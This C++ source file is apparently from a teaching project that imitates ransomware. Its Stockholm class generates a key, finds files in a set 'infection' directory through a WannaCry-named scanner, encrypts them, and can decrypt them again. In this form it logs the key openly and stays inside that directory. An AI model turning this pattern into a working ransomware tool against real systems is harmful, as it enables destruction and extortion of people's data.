#include "Stockholm.hpp"
#include <filesystem>

using std::shared_ptr;
using std::make_shared;
using std::string;
namespace fs = std::filesystem;

Stockholm::Stockholm(
	shared_ptr<ILogger> log,
	shared_ptr<IEncryptor> enc,
	shared_ptr<IFileScanner> scan,
	shared_ptr<IKeyGenerator> keyGen)
	: logger(log), encryptor(enc), scanner(scan), keyGenerator(keyGen)
{

	fileProcessor = make_shared<FileProcessor>(encryptor, logger);
}

int Stockholm::runEncryption()
{
	try
	{
		// Generate key
		string key = keyGenerator->generateKey();

		logger->info("=== STOCKHOLM ENCRYPTION STARTED ===");
		logger->info("Your encryption key (SAVE THIS!): " + key);
		logger->info("=====================================\n");

		// Scan for files
		auto files = scanner->scan(false);

		if (files.empty())
		{
			logger->info("No files to encrypt in " +
						 dynamic_cast<WannaCryScanner *>(scanner.get())->getInfectionPath());
			return 0;
		}

		logger->info("Found " + std::to_string(files.size()) + " file(s) to encrypt\n");

		// Process files
		int successCount = 0;
		for (const auto &file : files)
		{
			if (fileProcessor->encryptFile(file, key))
			{
				++successCount;
			}
		}

		logger->info("\n=== ENCRYPTION COMPLETE ===");
		logger->info("Processed " + std::to_string(successCount) + " of " +
					 std::to_string(files.size()) + " files");
		logger->info("Remember to save your key: " + key);

		return successCount > 0 ? 0 : 1;
	}
	catch (const std::exception &e)
	{
		logger->error("Encryption error: " + string(e.what()));
		return 1;
	}
}

int Stockholm::runDecryption(const string &key)
{
	try
	{
		// Validate key
		if (!keyGenerator->validateKey(key))
		{
			logger->error("Error: Key must be at least 16 characters long");
			return 1;
		}

		logger->info("=== STOCKHOLM DECRYPTION STARTED ===\n");

		// Scan for encrypted files
		auto files = scanner->scan(true);

		if (files.empty())
		{
			logger->info("No encrypted files found in " +
						 dynamic_cast<WannaCryScanner *>(scanner.get())->getInfectionPath());
			return 0;
		}

		logger->info("Found " + std::to_string(files.size()) + " file(s) to decrypt\n");

		// Process files
		int successCount = 0;
		for (const auto &file : files)
		{
			if (fileProcessor->decryptFile(file, key))
			{
				++successCount;
			}
		}

		logger->info("\n=== DECRYPTION COMPLETE ===");
		logger->info("Processed " + std::to_string(successCount) + " of " +
					 std::to_string(files.size()) + " files");

		return successCount > 0 ? 0 : 1;
	}
	catch (const std::exception &e)
	{
		logger->error("Decryption error: " + string(e.what()));
		return 1;
	}
}

int Stockholm::run(int argc, char *argv[])
{
	try
	{
		// Parse arguments
		if (!config.parseArguments(argc, argv))
		{
			return 1;
		}

		// Handle help and version
		if (config.getMode() == AppConfig::Mode::HELP)
		{
			config.displayHelp();
			return 0;
		}

		if (config.getMode() == AppConfig::Mode::VERSION)
		{
			config.displayVersion();
			return 0;
		}

		// Check infection directory exists
		auto wannaCryScanner = dynamic_cast<WannaCryScanner *>(scanner.get());
		if (!fs::exists(wannaCryScanner->getInfectionPath()))
		{
			logger->error("Error: Infection directory not found: " +
						  wannaCryScanner->getInfectionPath());
			logger->error("Please create the directory before running stockholm");
			return 1;
		}

		// Run encryption or decryption
		if (config.getMode() == AppConfig::Mode::ENCRYPT)
		{
			return runEncryption();
		}
		else
		{
			return runDecryption(config.getKey());
		}
	}
	catch (const std::exception &e)
	{
		logger->error("Fatal error: " + string(e.what()));
		return 1;
	}
}